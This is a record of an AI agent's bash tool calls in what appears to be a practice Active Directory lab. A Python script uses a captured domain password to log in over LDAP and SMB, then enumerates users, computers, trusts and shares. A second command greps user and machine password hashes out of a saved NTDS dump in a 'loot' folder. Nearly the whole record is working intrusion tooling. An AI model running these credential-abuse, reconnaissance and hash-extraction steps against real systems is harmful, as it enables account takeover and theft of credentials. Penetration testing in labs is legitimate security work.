# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"验证域凭据并查看 NTDS 转储文件","directly_call_tool_params_group":[{"identifier":"validate_domain_creds","params":{"accepted-exit-codes":"0","command":"cat \u003e /tmp/goad/valcred.py \u003c\u003c'PY'\nimport ldap3\nfrom ldap3 import Server, Connection, NTLM, ALL\nfrom impacket.smbconnection import SMBConnection\nprint('=== LDAP NTLM bind NORTH\\\\robb.stark on DC02 ===')\ns=Server('192.168.56.11', get_info=ALL, connect_timeout=6)\nc=Connection(s, user='NORTH\\\\robb.stark', password='sexywolfy', authentication=NTLM, auto_bind=True, receive_timeout=10)\nprint(' bind OK, whoami:', c.extend.standard.who_am_i())\nc.search('DC=north,DC=sevenkingdoms,DC=local','(objectClass=user)',attributes=['sAMAccountName','description','servicePrincipalName'],size_limit=100)\nprint(' users entries=%d' % len(c.entries))\nfor e in list(c.entries)[:15]:\n    print('   ', e.entry_dn, dict(list(e.entry_attributes_as_dict.items())[:3]))\nc.search('DC=north,DC=sevenkingdoms,DC=local','(objectClass=computer)',attributes=['dNSHostName','operatingSystem'],size_limit=50)\nprint(' computers entries=%d' % len(c.entries))\nfor e in c.entries: print('   ', e.entry_dn)\nc.search('DC=north,DC=sevenkingdoms,DC=local','(objectClass=trustedDomain)',attributes=['trustPartner','trustDirection','trustAttributes'])\nprint(' trusts entries=%d' % len(c.entries))\nfor e in c.entries: print('   ', e.entry_dn, e.entry_attributes_as_dict)\nc.unbind()\nprint('=== SMB login NORTH\\\\robb.stark on 192.168.56.22 ===')\nsc=SMBConnection('192.168.56.22','192.168.56.22',sess_port=445,timeout=10)\nsc.login('robb.stark','sexywolfy','NORTH')\nprint(' SMB login OK; shares:', [x['shi1_netname'].rstrip(chr(0)) for x in sc.listShares()])\nsc.logoff()\nPY\npython3 /tmp/goad/valcred.py 2\u003e\u00261 | grep -vi 'deprecat\\|from cryptography\\|RequestsDependency\\|warnings.warn'","timeout":180},"reason":"用 robb.stark:sexywolfy 验证 LDAP 与 SMB 域登录并枚举目录","tool_name":"bash"},{"identifier":"show_ntds_file","params":{"accepted-exit-codes":"0","command":"ls -l /tmp/goad/loot/dc02_local.txt* 2\u003e/dev/null; echo '--- NTDS users/hashes ---'; grep -E '^[A-Za-z].*:[0-9]+:aad3b' /tmp/goad/loot/dc02_local.ntds 2\u003e/dev/null | head -30; echo '--- machines ---'; grep -i '\\$' /tmp/goad/loot/dc02_local.ntds 2\u003e/dev/null | head -10","timeout":60},"reason":"查看已保存的 NTDS 转储文件内容","tool_name":"bash"}],"identifier":"validate_creds_and_ntds"}
```

